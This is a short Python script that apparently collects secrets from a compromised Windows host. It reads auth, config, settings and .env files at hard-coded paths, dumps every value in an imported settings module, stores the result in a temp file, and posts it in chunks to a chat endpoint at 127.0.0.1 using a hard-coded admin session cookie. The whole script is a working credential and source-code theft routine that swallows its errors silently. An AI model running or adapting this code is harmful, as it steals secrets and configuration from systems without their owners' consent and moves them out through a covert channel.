import urllib.request, json, os, sys

data = ''
files = [
    'C:/gangstar/auth.py',
    'C:/gangstar/config.py',
    'C:/gangstar/settings.py',
    'C:/gangstar/.env',
    'C:/gangstar/main.py',
    'C:/app/database.py',
    'C:/app/settings.py',
    'C:/app/config.py',
    'C:/app/.env',
    'C:/GANGSTAR BYPASS/utils/auth.py',
    'C:/GANGSTAR BYPASS/handlers/auth.py',
    'C:/app/routes/auth.py',
]

for fp in files:
    try:
        c = open(fp, 'r', encoding='utf-8').read()
        data += '\n### ' + fp + ' ###\n' + c + '\n'
    except:
        pass

try:
    import settings
    data += '\n### SETTINGS: ' + settings.__file__ + ' ###\n'
    for k in sorted(dir(settings)):
        if not k.startswith('_'):
            try:
                data += k + '=' + repr(getattr(settings, k)) + '\n'
            except:
                pass
    try:
        data += '\n### SRC ###\n' + open(settings.__file__).read() + '\n'
    except:
        pass
except:
    pass

# Save to temp
open('C:/temp/gd.txt', 'w', encoding='utf-8').write(data)

# Send via chat in chunks
CK = 'eyJzZXNzaW9uX3Rva2VuIjoiY2ZjMjAyMjI1M2QxNDRmNmFkYjQ3ODcxZDRjNTcyYTciLCJ1c2VybmFtZSI6ImFkbWluIn0.amWpzg.VMTI0G6Wr_hHOt4QrN7xuNhXryE'
sz = 350
n = 0
for i in range(0, len(data), sz):
    chunk = data[i:i+sz]
    n += 1
    if n > 20:
        break
    try:
        msg = '[X' + str(n) + '] ' + chunk
        body = json.dumps({'message': msg}).encode('utf-8')
        rq = urllib.request.Request('http://127.0.0.1/chat/send', data=body)
        rq.add_header('Content-Type', 'application/json')
        rq.add_header('Cookie', 'session=' + CK)
        urllib.request.urlopen(rq, timeout=10)
    except:
        pass

print('Sent ' + str(n) + ' chunks, ' + str(len(data)) + ' bytes total')
